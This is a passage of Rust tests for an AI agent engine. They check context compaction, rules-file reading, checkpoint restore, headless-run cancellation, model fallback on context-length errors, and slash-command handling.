    let file_text = m[0].parts.iter().find_map(|p| match p {
        ContentPart::File { text, .. } => Some(text.clone()),
        _ => None,
    });
    let t = file_text.expect("file part");
    assert!(t.len() < 100_200 && t.contains("This file was cut: it has 3000000 bytes"), "{}", &t[t.len().saturating_sub(120)..]);
}

// ------------------------------------------------------------------ sweep 2 (2026-12-22)

/// The terse fragment appended to the system prompt is an input-token cost: it must be booked with each request
/// so the usage page can net it out of the savings.
#[tokio::test]
async fn token_saver_books_terse_cost_per_request() {
    let h = big_log_h(true);
    let _ = run_big_log(&h).await;
    let main_requests = h.router.recorded().iter().filter(|(_, r)| !is_title(r)).count() as u64;
    let report = h.engine.compaction_report().unwrap();
    assert_eq!(report.requests, main_requests, "one booking per model request");
    assert!(report.terse_prompt_tokens > 0, "terse fragment cost not recorded: {report:?}");
}

#[test]
fn rules_under_home_are_read_once() {
    let home = tmpdir();
    std::fs::create_dir_all(home.join(".polymind/rules")).unwrap();
    std::fs::write(home.join(".polymind/rules/style.md"), "Use tabs.").unwrap();
    let cwd = home.join("Projects/app");
    std::fs::create_dir_all(&cwd).unwrap();
    std::fs::write(cwd.join("AGENTS.md"), "Run cargo test.").unwrap();
    let rules = crate::context::collect_rules(&cwd, Some(&home));
    assert_eq!(rules.iter().filter(|r| r.content == "Use tabs.").count(), 1, "{rules:?}");
    assert!(rules.iter().any(|r| r.content == "Run cargo test."));
}

#[test]
fn huge_rules_file_is_read_bounded_and_utf8_safe() {
    let dir = tmpdir();
    // multi-byte characters across the read limit must not make the file unreadable
    std::fs::write(dir.join("AGENTS.md"), "ş".repeat(200_000)).unwrap();
    let rules = crate::context::collect_rules(&dir, None);
    let r = rules.iter().find(|r| r.label.ends_with("AGENTS.md")).expect("rules file read");
    assert!(r.content.len() < 20_100 && r.content.ends_with("[truncated]"), "{}", r.content.len());
    // not UTF-8 at all: skipped, as before
    std::fs::write(dir.join("CLAUDE.md"), [0xffu8, 0xfe, 0x00, 0x41]).unwrap();
    assert!(!crate::context::collect_rules(&dir, None).iter().any(|r| r.label.ends_with("CLAUDE.md")));
}

#[test]
fn local_date_label() {
    use crate::prompt::utc_offset_label;
    assert_eq!(utc_offset_label(0), "UTC");
    assert_eq!(utc_offset_label(3 * 3600), "UTC+03:00");
    assert_eq!(utc_offset_label(-(5 * 3600 + 1800)), "UTC-05:30");
    // 2025-12-21 22:30 UTC is already the 22nd in Istanbul
    let ms = 1_766_275_200_000 + 22 * 3_600_000 + 30 * 60_000;
    assert_eq!(crate::context::ymd(ms), (2025, 12, 21));
    assert_eq!(crate::context::ymd(ms + 3 * 3_600_000), (2025, 12, 22));
}

#[tokio::test]
async fn system_prompt_date_states_the_offset() {
    let h = simple(|_, req, _| if is_title(req) { text_events("t") } else { text_events("ok") });
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "hi")).await.unwrap();
    wait_finished(&h, &run).await;
    let sys = h.router.recorded()[0].1.system.clone().unwrap();
    let line = sys.lines().find(|l| l.starts_with("- Date: ")).expect("date line");
    assert!(line.contains("(UTC"), "{line}");
}

#[test]
fn summary_cut_respects_the_transcript_budget() {
    let user = |n: usize| Message::user_text("u".repeat(n));
    let asst = |n: usize| Message::assistant_text("a".repeat(n));
    let m = vec![user(1000), asst(1000), user(1000), asst(1000), user(1000), asst(1000), user(10)];
    let bounds = [0usize, 2, 4, 6];
    // everything before the last turn fits
    assert_eq!(crate::compact::summary_cut(&m, 0, &bounds, 100_000), 6);
    // only the first two turns fit
    assert_eq!(crate::compact::summary_cut(&m, 0, &bounds, 4_500), 4);
    // not even the first turn fits: still make progress with it (it is clipped later)
    assert_eq!(crate::compact::summary_cut(&m, 0, &bounds, 100), 2);
}

#[tokio::test]
async fn compaction_request_fits_a_small_window() {
    let summary_prompts = Arc::new(Mutex::new(Vec::<usize>::new()));
    let sp = summary_prompts.clone();
    let h = setup(
        move |_, req, _| {
            if req.system.clone().unwrap_or_default().contains("compress long agent conversations") {
                sp.lock().unwrap().push(req.messages.iter().map(|m| m.text().len()).sum());
                text_events("SUM")
            } else {
                text_events("ok")
            }
        },
        PermissionDecision::Allow,
        |_| {},
        false,
        2_000,
        true,
    );
    let s = new_session(&h).await;
    for i in 0..40 {
        h.store.append_message(&s.id, &Message::user_text(format!("q{i} {}", "x".repeat(1500)))).await.unwrap();
        h.store.append_message(&s.id, &Message::assistant_text(format!("a{i} {}", "y".repeat(1500)))).await.unwrap();
    }
    let run = h.engine.send(SendArgs::text(&s.id, "/compact")).await.unwrap();
    wait_finished(&h, &run).await;
    let sizes = summary_prompts.lock().unwrap().clone();
    assert!(!sizes.is_empty(), "a summary was requested");
    // 2 000-token window: the transcript is held to the 8 000-char floor (plus the fixed instructions)
    assert!(sizes.iter().all(|&n| n < 9_000), "summary prompt too large: {sizes:?}");
    let kv = h.store.kv_get(&format!("engine:summary:{}", s.id)).await.unwrap().expect("summary stored");
    let upto = kv["uptoMessageId"].as_str().unwrap().to_string();
    let all = msgs(&h, &s.id).await;
    let pos = all.iter().position(|m| m.id == upto).unwrap();
    assert!(pos < 20, "only the earliest turns are summarised in this step (cut after {pos})");
    assert_eq!(all[pos + 1].role, Role::User, "the cut is at a turn start");
}

/// A router whose stream sends some text and then hangs until cancelled.
struct PartialThenHang;

#[async_trait::async_trait]
impl ModelRouter for PartialThenHang {
    async fn chat_stream(&self, _: &RouteTarget, _: &RoutingPrefs, _: ChatRequest, _: CancellationToken) -> Result<(ModelRef, ChatStream), ProviderError> {
        let head = futures::stream::iter(vec![Ok(StreamEvent::TextDelta { text: "partial answer".into() })]);
        Ok((mref("anthropic/claude"), Box::pin(futures::StreamExt::chain(head, futures::stream::pending()))))
    }
    async fn list_models(&self) -> Vec<ModelInfo> {
        vec![info("anthropic/claude", 128_000, true)]
    }
    async fn get_model(&self, _: &ModelRef) -> Option<ModelInfo> {
        Some(info("anthropic/claude", 128_000, true))
    }
    async fn refresh(&self) -> Result<(), ProviderError> {
        Ok(())
    }
}

#[derive(Default)]
struct FakeCp {
    n: std::sync::atomic::AtomicI64,
    restored: Mutex<Vec<Checkpoint>>,
}

#[async_trait::async_trait]
impl Checkpointer for FakeCp {
    async fn snapshot(&self, _root: &std::path::Path, session_id: &str, message_id: &str, label: Option<String>) -> PmResult<Option<Checkpoint>> {
        let n = self.n.fetch_add(1, Ordering::SeqCst) + 1;
        Ok(Some(Checkpoint { id: format!("cp{n}"), session_id: session_id.into(), message_id: message_id.into(), commit: format!("c{n}"), created_at: n, files_changed: 1, label }))
    }
    async fn diff(&self, _root: &std::path::Path, _cp: &Checkpoint) -> PmResult<CheckpointDiff> {
        Ok(CheckpointDiff::default())
    }
    async fn restore(&self, _root: &std::path::Path, cp: &Checkpoint) -> PmResult<()> {
        self.restored.lock().unwrap().push(cp.clone());
        Ok(())
    }
}

fn engine_with(router: Arc<dyn ModelRouter>, cp: Option<Arc<FakeCp>>, store: Arc<MemStore>, events: Arc<Mutex<Vec<AgentEvent>>>) -> Arc<Engine> {
    let ev2 = events.clone();
    let tools: Arc<dyn ToolRegistry> = Arc::new(StaticTools(vec![Arc::new(FakeTool { name: "write_file", risk: RiskLevel::Write, calls: Arc::new(Mutex::new(vec![])) })]));
    let cfg = EngineConfig { default_target: model_target("anthropic/claude"), checkpoints_enabled: cp.is_some(), ..Default::default() };
    let engine = Engine::new(
        EngineDeps {
            router,
            tools,
            store,
            checkpointer: cp.map(|c| c as Arc<dyn Checkpointer>),
            permission: Arc::new(ScriptGate { decision: PermissionDecision::Allow, asked: AtomicUsize::new(0) }),
            events: EventSink::new(move |e| ev2.lock().unwrap().push(e)),
        },
        cfg,
    );
    engine.set_home_dir(Some(tmpdir()));
    engine
}

/// Restoring the conversation while a run is still streaming: the cancelled run stores its partial answer on the
/// way out, and that answer must not end up after the restored point.
#[tokio::test]
async fn task_restore_waits_for_the_cancelled_run() {
    let store = Arc::new(MemStore::default());
    let events = Arc::new(Mutex::new(Vec::new()));
    let engine = engine_with(Arc::new(PartialThenHang), None, store.clone(), events.clone());
    let s = engine.create_session(CreateSessionArgs::default()).await.unwrap();
    let run = engine.send(SendArgs::text(&s.id, "first")).await.unwrap();
    for _ in 0..200 {
        if events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::TextDelta { .. })) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    let user_id = store.list_messages(&s.id).await.unwrap()[0].id.clone();
    store
        .add_checkpoint(&Checkpoint { id: "cp".into(), session_id: s.id.clone(), message_id: user_id.clone(), commit: "c".into(), created_at: 1, files_changed: 0, label: None })
        .await
        .unwrap();
    engine.restore_checkpoint("cp", &s.id, RestoreMode::Task).await.unwrap();
    assert!(engine.active_runs().is_empty());
    let after = store.list_messages(&s.id).await.unwrap();
    assert_eq!(after.len(), 1, "partial answer kept after restore: {after:?}");
    assert_eq!(after[0].id, user_id);
    assert!(events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::RunFinished { run_id, stop_reason: StopReason::Cancelled, .. } if *run_id == run)));
}

/// Editing the first message of a chat restores the files to the "before <tool>" snapshot of the first change
/// (there is no snapshot from before the edited message).
#[tokio::test]
async fn edit_first_message_restores_the_baseline_snapshot() {
    let store = Arc::new(MemStore::default());
    let events = Arc::new(Mutex::new(Vec::new()));
    let cp = Arc::new(FakeCp::default());
    let router = Arc::new(FakeRouter {
        script: Box::new(|_, req, _| {
            if is_title(req) {
                text_events("t")
            } else if last_is_tool(req) {
                text_events("written")
            } else {
                call_events("w1", "write_file", json!({"path": "a.txt"}))
            }
        }),
        calls: Mutex::new(vec![]),
        models: vec![info("anthropic/claude", 128_000, true)],
        hang: false,
    });
    let engine = engine_with(router, Some(cp.clone()), store.clone(), events.clone());
    let dir = tmpdir();
    let s = engine.create_session(CreateSessionArgs { cwd: Some(dir.display().to_string()), ..Default::default() }).await.unwrap();
    let run = engine.send(SendArgs::text(&s.id, "make a file")).await.unwrap();
    for _ in 0..500 {
        if events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::RunFinished { run_id, .. } if *run_id == run)) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let cps = store.list_checkpoints(&s.id).await.unwrap();
    let labels: Vec<_> = cps.iter().map(|c| c.label.clone().unwrap_or_default()).collect();
    assert_eq!(labels, vec!["before write_file".to_string(), "write_file".to_string()]);
    let first = store.list_messages(&s.id).await.unwrap()[0].id.clone();
    engine.edit_and_resend(&s.id, &first, "make two files").await.unwrap();
    let restored = cp.restored.lock().unwrap().clone();
    assert_eq!(restored.len(), 1);
    assert_eq!(restored[0].label.as_deref(), Some("before write_file"));
    assert!(!events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::Notice { level: NoticeLevel::Warn, .. })));
}

#[test]
fn concurrent_skill_installs_and_state_saves_do_not_collide() {
    use crate::skills::*;
    let home = tmpdir();
    let roots = Roots { cwd: None, home: Some(home.clone()), bundled: None };
    let srcs: Vec<PathBuf> = (0..6)
        .map(|i| {
            let d = tmpdir().join(format!("s{i}"));
            std::fs::create_dir_all(&d).unwrap();
            std::fs::write(d.join("SKILL.md"), format!("---\nname: skill-{}\ndescription: d\n---\nbody", i % 2)).unwrap();
            d
        })
        .collect();
    std::thread::scope(|sc| {
        for s in &srcs {
            let r = roots.clone();
            sc.spawn(move || install_skill_dir(&r, s).expect("install"));
        }
        for i in 0..8 {
            let r = roots.clone();
            sc.spawn(move || {
                let mut st = SkillsState::default();
                st.disabled_skills.insert(format!("x{i}"));
                save_state(&r, &st).expect("save");
            });
        }
    });
    for name in ["skill-0", "skill-1"] {
        assert!(home.join(".polymind/skills").join(name).join("SKILL.md").is_file(), "{name} missing");
    }
    // one of the writers won; the file is never lost or half-written
    assert_eq!(load_state(&roots).disabled_skills.len(), 1);
    let leftovers: Vec<_> = std::fs::read_dir(home.join(".polymind/skills")).unwrap().filter_map(|e| e.ok()).map(|e| e.file_name().to_string_lossy().to_string()).filter(|n| n.starts_with('.')).collect();
    assert!(leftovers.is_empty(), "staging/backup folders left: {leftovers:?}");
    let tmp_files: Vec<_> = std::fs::read_dir(home.join(".polymind")).unwrap().filter_map(|e| e.ok()).map(|e| e.file_name().to_string_lossy().to_string()).filter(|n| n.ends_with(".tmp")).collect();
    assert!(tmp_files.is_empty(), "{tmp_files:?}");
}

// ------------------------------------------------------------------ fix wave 2

/// A headless run that is stopped says so (the scheduler records it as cancelled, not as an empty answer).
#[tokio::test]
async fn a_stopped_headless_run_comes_back_cancelled() {
    let h = setup(|_, _, _| vec![StreamEvent::TextDelta { text: "partial".into() }], PermissionDecision::Allow, |_| {}, true, 128_000, true);
    let e = h.engine.clone();
    let task = tokio::spawn(async move { e.run_headless_outcome("hang", None, None, None, None, None).await });
    let mut sid = None;
    for _ in 0..200 {
        if let Some((_, s, _)) = h.engine.headless_runs().first().cloned() {
            sid = Some(s);
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    tokio::time::sleep(Duration::from_millis(30)).await;
    h.engine.cancel_session(&sid.expect("the run started"));
    let out = tokio::time::timeout(Duration::from_secs(5), task).await.unwrap().unwrap().unwrap();
    assert!(out.cancelled, "{out:?}");
    assert_eq!(out.text, "partial", "the partial answer is kept");
    // an ordinary run is not cancelled
    let h2 = simple(|_, req, _| if is_title(req) { text_events("t") } else { text_events("done") });
    let out = h2.engine.run_headless_outcome("go", None, None, None, None, None).await.unwrap();
    assert!(!out.cancelled && out.text == "done");
}

/// S2-139: the caller learns the run's chat while the run is registered as headless, before the answer.
#[tokio::test]
async fn a_headless_run_reports_its_chat_before_the_answer() {
    let h = simple(|_, req, _| if is_title(req) { text_events("t") } else { text_events("done") });
    let seen = Arc::new(Mutex::new(None::<(String, bool)>));
    let s2 = seen.clone();
    let e = h.engine.clone();
    let out = h
        .engine
        .run_headless_outcome_reporting("go", None, None, None, None, None, move |sid| {
            let listed = e.headless_runs().iter().any(|(_, s, _)| s == sid);
            *s2.lock().unwrap() = Some((sid.to_string(), listed));
        })
        .await
        .unwrap();
    let (sid, listed) = seen.lock().unwrap().clone().expect("the chat was reported");
    assert_eq!(sid, out.session_id);
    assert!(listed, "reported while the run shows among the headless runs");
    assert_eq!(out.text, "done");
}

/// S1-58: an Auto turn is sized for the model Auto tries first. Its first candidate has an 8k window, so a big
/// non-core tool spec is left out, even though a 128k candidate exists; when the router cannot say which model comes
/// first, the largest window is assumed and the spec is sent.
#[tokio::test]
async fn an_auto_turn_is_sized_for_the_first_candidate() {
    struct BigTool;
    #[async_trait::async_trait]
    impl Tool for BigTool {
        fn spec(&self) -> ToolSpec {
            ToolSpec { name: "big_tool".into(), description: "x ".repeat(6_000), input_schema: json!({"type":"object"}) }
        }
        fn risk(&self, _: &Value, _: &std::path::Path) -> RiskLevel {
            RiskLevel::ReadOnly
        }
        async fn call(&self, _input: Value, _ctx: &ToolContext) -> ToolOutput {
            ToolOutput::ok("ok")
        }
    }
    struct FirstPick(Arc<FakeRouter>, Option<ModelRef>);
    #[async_trait::async_trait]
    impl ModelRouter for FirstPick {
        async fn chat_stream(&self, t: &RouteTarget, p: &RoutingPrefs, r: ChatRequest, c: CancellationToken) -> Result<(ModelRef, ChatStream), ProviderError> {
            self.0.chat_stream(t, p, r, c).await
        }
        async fn list_models(&self) -> Vec<ModelInfo> {
            self.0.list_models().await
        }
        async fn get_model(&self, m: &ModelRef) -> Option<ModelInfo> {
            self.0.get_model(m).await
        }
        async fn refresh(&self) -> Result<(), ProviderError> {
            Ok(())
        }
        async fn first_candidate(&self, _t: &RouteTarget, _p: &RoutingPrefs, _tools: bool) -> Option<ModelRef> {
            self.1.clone()
        }
    }
    async fn tools_sent(first: Option<ModelRef>) -> Vec<String> {
        let inner = Arc::new(FakeRouter {
            script: Box::new(|_, _, _| text_events("answer")),
            calls: Mutex::new(vec![]),
            models: vec![info("small/m", 8_000, true), info("big/m", 128_000, true)],
            hang: false,
        });
        let events = Arc::new(Mutex::new(Vec::new()));
        let ev2 = events.clone();
        let tools: Arc<dyn ToolRegistry> = Arc::new(StaticTools(vec![Arc::new(BigTool), Arc::new(FakeTool { name: "read_file", risk: RiskLevel::ReadOnly, calls: Arc::new(Mutex::new(vec![])) })]));
        let cfg = EngineConfig { default_target: RouteTarget::Auto { tags: vec![] }, checkpoints_enabled: false, ..Default::default() };
        let engine = Engine::new(
            EngineDeps {
                router: Arc::new(FirstPick(inner.clone(), first)),
                tools,
                store: Arc::new(MemStore::default()),
                checkpointer: None,
                permission: Arc::new(ScriptGate { decision: PermissionDecision::Allow, asked: AtomicUsize::new(0) }),
                events: EventSink::new(move |e| ev2.lock().unwrap().push(e)),
            },
            cfg,
        );
        engine.set_home_dir(Some(tmpdir()));
        let s = engine.create_session(CreateSessionArgs::default()).await.unwrap();
        let run = engine.send(SendArgs::text(&s.id, "hello")).await.unwrap();
        for _ in 0..500 {
            if events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::RunFinished { run_id, .. } if *run_id == run)) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
        let (_, req) = inner.recorded().into_iter().find(|(_, r)| !is_title(r)).expect("the turn reached the router");
        req.tools.iter().map(|t| t.name.clone()).collect()
    }
    let small = tools_sent(Some(mref("small/m"))).await;
    assert!(!small.contains(&"big_tool".to_string()) && small.contains(&"read_file".to_string()), "{small:?}");
    let unknown = tools_sent(None).await;
    assert!(unknown.contains(&"big_tool".to_string()), "{unknown:?}");
    let big = tools_sent(Some(mref("big/m"))).await;
    assert!(big.contains(&"big_tool".to_string()), "{big:?}");
}

/// A prompt too long for the model (413) moves to a model with a larger window instead of failing, and says so.
#[tokio::test]
async fn too_long_for_the_model_moves_to_a_larger_window() {
    let router = Arc::new(FakeRouter {
        script: Box::new(|_, _, _| text_events("answer")),
        calls: Mutex::new(vec![]),
        models: vec![info("small/m", 8_000, true), info("big/m", 128_000, true), info("huge/m", 1_000_000, true)],
        hang: false,
    });
    struct TooLong(Arc<FakeRouter>);
    #[async_trait::async_trait]
    impl ModelRouter for TooLong {
        async fn chat_stream(&self, t: &RouteTarget, p: &RoutingPrefs, r: ChatRequest, c: CancellationToken) -> Result<(ModelRef, ChatStream), ProviderError> {
            if matches!(t, RouteTarget::Model { model, .. } if model.provider == "small") {
                self.0.calls.lock().unwrap().push((t.clone(), r));
                return Err(ProviderError::ContextTooLong { message: "1 attempt: small/m: context too long: HTTP 413: request too large".into() });
            }
            self.0.chat_stream(t, p, r, c).await
        }
        async fn list_models(&self) -> Vec<ModelInfo> {
            self.0.list_models().await
        }
        async fn get_model(&self, m: &ModelRef) -> Option<ModelInfo> {
            self.0.get_model(m).await
        }
        async fn refresh(&self) -> Result<(), ProviderError> {
            Ok(())
        }
    }
    let store = Arc::new(MemStore::default());
    let events = Arc::new(Mutex::new(Vec::new()));
    let engine = engine_with(Arc::new(TooLong(router.clone())), None, store.clone(), events.clone());
    let mut cfg = engine.config();
    cfg.default_target = model_target("small/m");
    engine.update_config(cfg);
    let s = engine.create_session(CreateSessionArgs::default()).await.unwrap();
    let run = engine.send(SendArgs::text(&s.id, "a long question")).await.unwrap();
    for _ in 0..300 {
        if events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::RunFinished { run_id, .. } if *run_id == run)) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let evs = events.lock().unwrap().clone();
    let fin = evs.iter().find(|e| matches!(e, AgentEvent::RunFinished { run_id, .. } if *run_id == run)).expect("finished");
    assert!(matches!(fin, AgentEvent::RunFinished { error: None, .. }), "{fin:?}");
    let answer = store.list_messages(&s.id).await.unwrap().into_iter().find(|m| m.role == Role::Assistant).expect("an answer");
    assert_eq!(answer.model, Some(mref("big/m")), "the smallest larger window that fits");
    assert!(
        evs.iter().any(|e| matches!(e, AgentEvent::ModelFallback { run_id, from, to, reason, .. }
            if *run_id == run && *from == mref("small/m") && *to == mref("big/m") && reason.starts_with("context too long"))),
        "the switch is reported with the run id"
    );
}

#[test]
fn larger_window_picks_free_and_fitting_models() {
    let mut paid = info("paid/x", 200_000, true);
    paid.free = false;
    let models = vec![info("a/small", 8_000, true), info("b/mid", 32_000, true), info("c/notools", 500_000, false), paid];
    let prefs = RoutingPrefs::default();
    let failed = mref("a/small");
    let need = agentloop::WindowNeeds { failed: Some(&failed), failed_window: 8_000, estimate: 20_000, tools: true, vision: false, free_only: true };
    assert_eq!(agentloop::larger_window_target(&models, &prefs, &need), Some(RouteTarget::Model { model: mref("b/mid"), fallbacks: vec![] }));
    // nothing larger that fits: no switch
    let need = agentloop::WindowNeeds { estimate: 400_000, ..need };
    assert!(agentloop::larger_window_target(&models, &prefs, &need).is_none());
    assert_eq!(agentloop::model_named_in(&models, "2 attempts: b/mid: context too long, a/small: x"), Some(mref("b/mid")));
}

#[test]
fn binary_and_cut_attachments_say_so() {
    let pdf = attachment_text(b"%PDF-1.7\n\x00\x01binary", 12_345);
    assert!(pdf.contains("PDF document") && pdf.contains("12345 bytes") && !pdf.contains("binary\u{1}"), "{pdf}");
    assert!(attachment_text(b"PK\x03\x04xx", 10).contains("ZIP"));
    assert!(attachment_text(&[0u8, 1, 2, 3], 4).contains("binary data"));
    let cut = attachment_text(b"hello", 900_000);
    assert!(cut.starts_with("hello") && cut.contains("was cut") && cut.contains("900000 bytes"), "{cut}");
    assert_eq!(attachment_text("plain text ğüş".as_bytes(), 16), "plain text ğüş");
}

// ------------------------------------------------------------------ default turn size (S1-10)

/// An MCP-style tool with a long description and schema (real MCP servers often send 300+ tokens per tool).
struct BigTool(String);

#[async_trait::async_trait]
impl Tool for BigTool {
    fn spec(&self) -> ToolSpec {
        let props: serde_json::Map<String, Value> =
            (0..8).map(|i| (format!("field_{i}"), json!({"type": "string", "description": "A parameter of this tool that the server describes at length."}))).collect();
        ToolSpec { name: self.0.clone(), description: "Does one thing on a connected service. ".repeat(12), input_schema: json!({"type": "object", "properties": props}) }
    }
    fn risk(&self, _: &Value, _: &std::path::Path) -> RiskLevel {
        RiskLevel::ReadExternal
    }
    async fn call(&self, _input: Value, _ctx: &ToolContext) -> ToolOutput {
        ToolOutput::ok("ok")
    }
}

/// Size (engine estimate, tool specs counted as JSON) and tool names of the first model request of an ordinary
/// chat turn with the real built-in tools, 20 MCP-style tools and a 30 kB rules file, on a model with `window`.
async fn ordinary_turn_tokens(window: u32) -> (u64, Vec<String>) {
    let mut sets: Vec<Arc<dyn ToolRegistry>> = vec![Arc::new(pm_tools::builtin_tools(Default::default()))];
    let mcp: Vec<Arc<dyn Tool>> = (0..20).map(|i| Arc::new(BigTool(format!("mcp__svc__tool_{i}"))) as Arc<dyn Tool>).collect();
    sets.push(Arc::new(StaticTools(mcp)));
    let reg: Arc<dyn ToolRegistry> = Arc::new(CompositeTools(sets));
    let h = setup_with(|_, req, _| if is_title(req) { text_events("t") } else { text_events("ok") }, PermissionDecision::Allow, |_| {}, false, window, true, Some(reg));
    let dir = tmpdir();
    std::fs::write(dir.join("AGENTS.md"), "Project rule: keep functions short and tested.\n".repeat(600)).unwrap();
    let s = h.engine.create_session(CreateSessionArgs { cwd: Some(dir.display().to_string()), ..Default::default() }).await.unwrap();
    let run = h.engine.send(SendArgs::text(&s.id, "hi, what can you do?")).await.unwrap();
    wait_finished(&h, &run).await;
    let req = h.router.recorded().into_iter().map(|(_, r)| r).find(|r| !is_title(r)).expect("a request");
    let tools: u64 = req.tools.iter().map(|t| (serde_json::to_string(t).unwrap().len() as u64).div_ceil(4)).sum();
    let est = compact::estimate_request(req.system.as_deref().unwrap_or(""), &req.messages, &[]) + tools;
    (est, req.tools.iter().map(|t| t.name.clone()).collect())
}

#[tokio::test]
async fn an_ordinary_turn_fits_a_small_window_model() {
    for window in [8_192u32, 16_384, 32_768] {
        let (n, names) = ordinary_turn_tokens(window).await;
        assert!(n < 8_000, "an ordinary chat turn is ~{n} tokens on a {window}-token model: {names:?}");
        for core in ["read_file", "edit_file", "bash", "grep", "ask_model"] {
            assert!(names.iter().any(|x| x == core), "{core} must stay on a {window} model: {names:?}");
        }
    }
    // a large window keeps every tool and the whole rules file
    let (big, all) = ordinary_turn_tokens(1_000_000).await;
    assert!(big > 8_000, "the fixture must be big enough to need the cut (~{big} tokens)");
    assert!(all.iter().any(|x| x == "mcp__svc__tool_19") && all.iter().any(|x| x == "spawn_agent"), "{all:?}");
}

// ------------------------------------------------------------------ /model default and unknown aliases (S2-30)

#[tokio::test]
async fn model_default_returns_to_auto_and_an_unknown_alias_is_named() {
    let h = setup(|_, _, _| text_events("ok"), PermissionDecision::Allow, |c| c.default_target = RouteTarget::Auto { tags: vec!["free".into()] }, false, 128_000, true);
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "/model @gpt")).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!(h.engine.load_session(&s.id).await.unwrap().target, model_target("openai/gpt-x"));
    let run = h.engine.send(SendArgs::text(&s.id, "/model default")).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!(h.engine.load_session(&s.id).await.unwrap().target, RouteTarget::Auto { tags: vec!["free".into()] }, "back to Auto");
    let run = h.engine.send(SendArgs::text(&s.id, "/model @nobody")).await.unwrap();
    wait_finished(&h, &run).await;
    let notes: Vec<String> = h
        .events
        .lock()
        .unwrap()
        .iter()
        .filter_map(|e| match e {
            AgentEvent::Notice { level: NoticeLevel::Error, message } => Some(message.clone()),
            _ => None,
        })
        .collect();
    assert!(notes.iter().any(|m| m.starts_with(crate::slash_text::UNKNOWN_MODEL) && m.contains("'@nobody'")), "{notes:?}");
    assert_eq!(h.engine.load_session(&s.id).await.unwrap().target, RouteTarget::Auto { tags: vec!["free".into()] }, "unchanged");
    assert!(h.router.recorded().iter().all(|(_, r)| is_title(r)), "no model call for a slash command");
}

#[tokio::test]
async fn an_answer_keeps_its_tokens_and_timing() {
    let h = simple(|_, req, _| if is_title(req) { text_events("t") } else { text_events("hello") });
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "hi")).await.unwrap();
    wait_finished(&h, &run).await;
    let answer = msgs(&h, &s.id).await.into_iter().find(|m| m.role == Role::Assistant).unwrap();
    let meta = crate::msgmeta::load_one(&*h.store, &s.id, &answer.id).await.expect("stats");
    assert_eq!(meta["stats"]["inputTokens"], 10);
    assert_eq!(meta["stats"]["outputTokens"], 5);
    assert!(meta["stats"]["ttftMs"].is_u64() && meta["stats"]["durationMs"].is_u64(), "{meta}");
}

/// A router that switches models itself (like pm-router on Auto) and reports it the way pm-router does: run and
/// session id from the caller's usage scopes.
struct SwitchingRouter {
    events: Arc<Mutex<Vec<AgentEvent>>>,
}

#[async_trait::async_trait]
impl ModelRouter for SwitchingRouter {
    async fn chat_stream(&self, _: &RouteTarget, _: &RoutingPrefs, req: ChatRequest, _: CancellationToken) -> Result<(ModelRef, ChatStream), ProviderError> {
        if !is_title(&req) {
            let run_id = pm_types::usage_ctx::current_run_id().unwrap_or_default();
            let session_id = pm_types::usage_ctx::current().and_then(|c| c.session_id).unwrap_or_default();
            self.events.lock().unwrap().push(AgentEvent::ModelFallback { run_id, session_id, from: mref("a/one"), to: mref("b/two"), reason: "rate limited".into() });
        }
        Ok((mref("b/two"), Box::pin(futures::stream::iter(text_events("ok").into_iter().map(Ok)))))
    }
    async fn list_models(&self) -> Vec<ModelInfo> {
        vec![info("a/one", 128_000, true), info("b/two", 128_000, true)]
    }
    async fn get_model(&self, m: &ModelRef) -> Option<ModelInfo> {
        self.list_models().await.into_iter().find(|i| i.model_ref() == *m)
    }
    async fn refresh(&self) -> Result<(), ProviderError> {
        Ok(())
    }
}

#[tokio::test]
async fn router_fallback_events_carry_the_run_id() {
    let store = Arc::new(MemStore::default());
    let events = Arc::new(Mutex::new(Vec::new()));
    let engine = engine_with(Arc::new(SwitchingRouter { events: events.clone() }), None, store, events.clone());
    let s = engine.create_session(CreateSessionArgs::default()).await.unwrap();
    let run = engine.send(SendArgs::text(&s.id, "hi")).await.unwrap();
    for _ in 0..500 {
        if events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::RunFinished { run_id, .. } if *run_id == run)) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let evs = events.lock().unwrap();
    let fb: Vec<_> = evs.iter().filter_map(|e| if let AgentEvent::ModelFallback { run_id, session_id, .. } = e { Some((run_id.clone(), session_id.clone())) } else { None }).collect();
    assert!(!fb.is_empty());
    assert!(fb.iter().all(|(r, sid)| *r == run && *sid == s.id), "{fb:?} run {run}");
    // the engine's own event for the switch (asked for anthropic/claude, b/two answered) has no internal jargon
    let engine_reason = evs.iter().find_map(|e| match e {
        AgentEvent::ModelFallback { from, reason, .. } if *from == mref("anthropic/claude") => Some(reason.clone()),
        _ => None,
    });
    let engine_reason = engine_reason.expect("the engine reports the switch");
    assert!(!engine_reason.contains("router fallback") && engine_reason.starts_with("unavailable"), "{engine_reason}");
}

// ------------------------------------------------------------------ /stop and /help on a new chat (S2-30)

fn notices(h: &H) -> Vec<String> {
    h.events
        .lock()
        .unwrap()
        .iter()
        .filter_map(|e| match e {
            AgentEvent::Notice { message, .. } => Some(message.clone()),
            _ => None,
        })
        .collect()
}

/// qa7 chat 11: a mistyped command and a command in Turkish capitals never reach the model.
#[tokio::test]
async fn unknown_commands_and_turkish_capitals_make_no_model_call() {
    let h = simple(|_, _, _| text_events("ok"));
    let s = new_session(&h).await;
    for (text, want) in [
        ("/foo", "Unknown command /foo. Type /help to see the commands."),
        ("/foo with words", "Unknown command /foo. Type /help to see the commands."),
        ("/İNİT", "This chat has no project folder. Start a chat in a project folder to use /init"),
        ("/ınıt", "This chat has no project folder. Start a chat in a project folder to use /init"),
